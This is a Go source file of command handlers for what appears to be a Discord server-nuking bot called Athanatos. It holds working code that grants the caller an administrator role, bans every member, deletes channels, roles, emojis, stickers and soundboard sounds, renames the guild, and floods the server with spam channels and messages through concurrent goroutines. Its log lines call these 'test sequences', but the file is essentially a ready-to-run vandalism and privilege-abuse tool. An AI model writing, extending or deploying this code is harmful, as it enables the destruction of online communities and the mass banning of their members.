package commands

import (
	"Athanatos/core/bypass"
	"Athanatos/core/creating"
	"Athanatos/core/env_helper"
	"Athanatos/core/removing"
	"Athanatos/core/requests"
	"Athanatos/core/start_end"
	"encoding/json"
	"fmt"
	"sync"
	"time"

	"github.com/bwmarrin/discordgo"
	"github.com/joho/godotenv"
)

func rejectUnauthorized(s *discordgo.Session, m *discordgo.MessageCreate, allowNonOwners, deleteCommandOnFailure bool) bool {
	if m.Author.ID == env_helper.Env.BOT_OWNER_ID || allowNonOwners {
		return false
	}
	if env_helper.Env.SUPPRESS_INVALID_CREDS_MSG {
		fmt.Printf("Received command from non-owner @%v (UID %v) but not acted on or deleted.\n", m.Author.Username, m.Author.ID)
		return true
	}
	if deleteCommandOnFailure {
		s.ChannelMessageDelete(m.ChannelID, m.ID)
	}
	fmt.Printf("Command from @%v (%v) rejected, announced, and deleted.\n", m.Author.Username, m.Author.ID)
	s.ChannelMessageSend(m.ChannelID, "# **Error!**\n`You are not the bot owner.`")
	return true
}

func AdminMe(s *discordgo.Session, m *discordgo.MessageCreate) {
	if s == nil || s.State == nil || s.State.User == nil || m == nil || m.Author == nil {
		return
	}

	if m.Author.ID == s.State.User.ID {
		return
	}

	if m.Content != ".admin_me" {
		return
	}

	if rejectUnauthorized(s, m, false, false) {
		return
	}

	_ = s.ChannelMessageDelete(m.ChannelID, m.ID)

	roleName := env_helper.Env.ROLE_NAME

	permissions := int64(8)
	hoist := true
	mentionable := true
	role, err := s.GuildRoleCreate(m.GuildID, &discordgo.RoleParams{
		Name:        roleName,
		Permissions: &permissions,
		Hoist:       &hoist,
		Mentionable: &mentionable,
	})
	if err != nil {
		fmt.Println("Error creating admin role:", err)
		return
	}

	if err := s.GuildMemberRoleAdd(m.GuildID, m.Author.ID, role.ID); err != nil {
		fmt.Println("Error assigning admin role:", err)
		return
	}
	guild, _ := s.Guild(m.GuildID)
	fmt.Printf("Finished .admin_me test sequence on %s (%v) @ %v\n", guild.Name, m.GuildID, time.Now().Format("01-02-2006 15:05"))

}

func Leave(s *discordgo.Session, m *discordgo.MessageCreate) {
	if s == nil || s.State == nil || s.State.User == nil || m == nil || m.Author == nil {
		return
	}

	if m.Author.ID == s.State.User.ID {
		return
	}

	if m.Content != ".leave" {
		return
	}

	if rejectUnauthorized(s, m, false, false) {
		return
	}

	s.ChannelMessageDelete(m.ChannelID, m.ID)
	start_end.Leave(s, m)

	guild, _ := s.Guild(m.GuildID)
	fmt.Printf("Finished .leave test sequence on %s (%v) @ %v\n", guild.Name, m.GuildID, time.Now().Format("01-02-2006 15:05"))

}

func BanAll(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}

	godotenv.Load()

	NON_OWNERS_CAN_NUKE := env_helper.Env.NON_OWNERS_CAN_NUKE

	if m.Content == ".ban_all" {
		if rejectUnauthorized(s, m, NON_OWNERS_CAN_NUKE, false) {
			return
		}
		s.ChannelMessageDelete(m.ChannelID, m.ID)
		wg.Add(1)
		go func() {
			defer wg.Done()
			removing.MemberBan(s, m)
		}()
		wg.Wait()
		guild, _ := s.Guild(m.GuildID)
		fmt.Printf("Finished .ban_all test sequence on %s (%v) @ %v\n", guild.Name, m.GuildID, time.Now().Format("01-02-2006 15:05"))
	} else {
		return
	}
}

func AttackChannels(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}
	if m.Content != ".attack_channels" {
		return
	}
	NON_OWNERS_CAN_NUKE := env_helper.Env.NON_OWNERS_CAN_NUKE
	if rejectUnauthorized(s, m, NON_OWNERS_CAN_NUKE, false) {
		return
	}

	channels, err := s.GuildChannels(m.GuildID)
	if err != nil {
		return
	}
	creating.DeleteChannels(s, channels)

	// Let's make another channel for convenience in case the user wants to deploy another cmd.
	CHANNEL_NAME := env_helper.Env.CHANNEL_NAME

	dataMap := map[string]string{"name": string(CHANNEL_NAME), "type": "0"}
	jsonData, _ := json.Marshal(dataMap)

	_ = requests.Sendhttp("https://discord.com/api/v9/guilds/"+m.GuildID+"/channels", "POST", jsonData)

	guild, _ := s.Guild(m.GuildID)
	fmt.Printf("Finished .attack_channels test sequence on %s (%v) @ %v\n", guild.Name, m.GuildID, time.Now().Format("01-02-2006 15:05"))

}

func RuinSettings(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}
	if m.Content != ".ruin_settings" {
		return
	}
	NON_OWNERS_CAN_NUKE := env_helper.Env.NON_OWNERS_CAN_NUKE
	if rejectUnauthorized(s, m, NON_OWNERS_CAN_NUKE, true) {
		return
	}
	s.ChannelMessageDelete(m.ChannelID, m.ID)

	creating.GuildRename(s, m)
	bypass.PhoneLock(m)

	creating.EditRoles(s, m)
	guild, _ := s.Guild(m.GuildID)
	fmt.Printf("Finished .ruin_settings test sequence on %s (%v) @ %v\n", guild.Name, m.GuildID, time.Now().Format("01-02-2006 15:05"))

}

func AttackRoles(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}
	if m.Content != ".attack_roles" {
		return
	}
	NON_OWNERS_CAN_NUKE := env_helper.Env.NON_OWNERS_CAN_NUKE
	if rejectUnauthorized(s, m, NON_OWNERS_CAN_NUKE, true) {
		return
	}
	s.ChannelMessageDelete(m.ChannelID, m.ID)

	wg.Add(1)
	go func() {
		defer wg.Done()
		creating.DeleteRoles(s, m)
	}()
	wg.Wait()

	creating.EditRoles(s, m)

	ROLES_SPAM_CT := env_helper.Env.ROLES_SPAM_CT

	for i := 0; i < ROLES_SPAM_CT; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			creating.RolesSpam(s, m)
		}()
	}
	wg.Wait()

	guild, _ := s.Guild(m.GuildID)
	fmt.Printf("Finished .attack_roles test sequence on %s (%v) @ %v\n", guild.Name, m.GuildID, time.Now().Format("01-02-2006 15:05"))

}

func FloodMessages(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}
	if m.Content != ".flood_messages" {
		return
	}
	NON_OWNERS_CAN_NUKE := env_helper.Env.NON_OWNERS_CAN_NUKE
	if rejectUnauthorized(s, m, NON_OWNERS_CAN_NUKE, true) {
		return
	}
	s.ChannelMessageDelete(m.ChannelID, m.ID)

	channels, err := s.GuildChannels(m.GuildID)
	if err != nil {
		fmt.Println("Error getting guild channels: ", err)
		return
	}

	user, err := s.User("@me")
	if err != nil {
		fmt.Println("Error getting bot user: ", err)
		return
	}

	creating.FloodExistingChannels(
		s,
		m,
		channels,
		user.Username,
		discordgo.EndpointUserAvatar(user.ID, user.Avatar),
	)
	guild, _ := s.Guild(m.GuildID)
	fmt.Printf("Finished .flood_messages test sequence on %s (%v) @ %v\n", guild.Name, m.GuildID, time.Now().Format("01-02-2006 15:05"))

}

func FloodChannels(s *discordgo.Session, m *discordgo.MessageCreate, wg *sync.WaitGroup) {
	if m.Author.ID == s.State.User.ID {
		return
	}
	if m.Content != ".flood_channels" {
		return
	}
	NON_OWNERS_CAN_NUKE := env_helper.Env.NON_OWNERS_CAN_NUKE
	if rejectUnauthorized(s, m, NON_OWNERS_CAN_NUKE, true) {
		return
	}
	s.ChannelMessageDelete(m.ChannelID, m.ID)

	CHANNEL_NAME := env_helper.Env.CHANNEL_NAME

	CHANNELS_SPAM_CT := env_helper.Env.CHANNELS_SPAM_CT

	createChannel := func() {
		defer wg.Done()
		dataMap := map[string]string{"name": string(CHANNEL_NAME), "type": "0"}
		jsonData, _ := json.Marshal(dataMap)
		_ = requests.Sendhttp("https://discord.com/api/v9/guilds/"+m.GuildID+"/channels", "POST", jsonData)
	}

	start := make(chan struct{})
	for i := 0; i < CHANNELS_SPAM_CT; i++ {
		wg.Add(1)

		go func() {
			<-start // Wait until the channel is closed
			createChannel()
		}()
	}

	close(start) // Release ALL goroutines simultaneously
	wg.Wait()
	guild, _ := s.Guild(m.GuildID)
	fmt.Printf("Finished .flood_channels test sequence on %s (%v) @ %v\n", guild.Name, m.GuildID, time.Now().Format("01-02-2006 15:05"))

}

func LeaveEveryServer(s *discordgo.Session, m *discordgo.MessageCreate) {
	BOT_OWNER_ID := env_helper.Env.BOT_OWNER_ID

	if m.Author.ID == s.State.User.ID {
		return
	}

	if m.Content != ".overcharge" {
		return
	}

	if m.Content == ".overcharge" && m.Author.ID == BOT_OWNER_ID {
		s.ChannelMessageDelete(m.ChannelID, m.ID)

		guilds := s.State.Guilds
		smoothed := requests.Smooth(guilds)

		for _, ch := range smoothed {
			wg := new(sync.WaitGroup)
			wg.Add(len(ch))
			for _, guild := range ch {
				go func(guild *discordgo.Guild) {
					defer wg.Done()
					s.GuildLeave(guild.ID)
				}(guild)
			}
			wg.Wait()
		}
		guild, _ := s.Guild(m.GuildID)
		fmt.Printf("Finished .overcharge sequence on %s (%v) @ %v\n", guild.Name, m.GuildID, time.Now().Format("01-02-2006 15:05"))

	} else {
		s.ChannelMessageDelete(m.ChannelID, m.ID)
	}
}

func AttackEmojis(s *discordgo.Session, m *discordgo.MessageCreate) {
	BOT_OWNER_ID := env_helper.Env.BOT_OWNER_ID

	if m.Author.ID == s.State.User.ID {
		return
	}

	if m.Content != ".attack_emojis" {
		return
	}

	if m.Content == ".attack_emojis" && m.Author.ID == BOT_OWNER_ID {
		s.ChannelMessageDelete(m.ChannelID, m.ID)
		removing.EmojiDelete(s, m)
		removing.EmojiSpam(s, m)

		guild, _ := s.Guild(m.GuildID)
		fmt.Printf("Finished .attack_emojis test sequence on %s (%v) @ %v\n", guild.Name, m.GuildID, time.Now().Format("01-02-2006 15:05"))
	}
}

func AttackStickers(s *discordgo.Session, m *discordgo.MessageCreate) {
	BOT_OWNER_ID := env_helper.Env.BOT_OWNER_ID

	if m.Author.ID == s.State.User.ID {
		return
	}

	if m.Content != ".attack_stickers" {
		return
	}

	if m.Content == ".attack_stickers" && m.Author.ID == BOT_OWNER_ID {
		s.ChannelMessageDelete(m.ChannelID, m.ID)
		removing.StickerDelete(s, m)

		guild, _ := s.Guild(m.GuildID)
		fmt.Printf("Finished .attack_stickers test sequence on %s (%v) @ %v\n", guild.Name, m.GuildID, time.Now().Format("01-02-2006 15:05"))
	}
}

func AttackSoundboard(s *discordgo.Session, m *discordgo.MessageCreate) {
	if m.Author.ID == s.State.User.ID {
		return
	}
	if m.Content != ".attack_soundboard" {
		return
	}
	NON_OWNERS_CAN_NUKE := env_helper.Env.NON_OWNERS_CAN_NUKE
	if rejectUnauthorized(s, m, NON_OWNERS_CAN_NUKE, true) {
		return
	}
	s.ChannelMessageDelete(m.ChannelID, m.ID)

	removing.DeleteSoundboardSounds(s, m)

	guild, _ := s.Guild(m.GuildID)
	fmt.Printf("Finished .attack_soundboard test sequence on %s (%v) @ %v\n", guild.Name, m.GuildID, time.Now().Format("01-02-2006 15:05"))
}
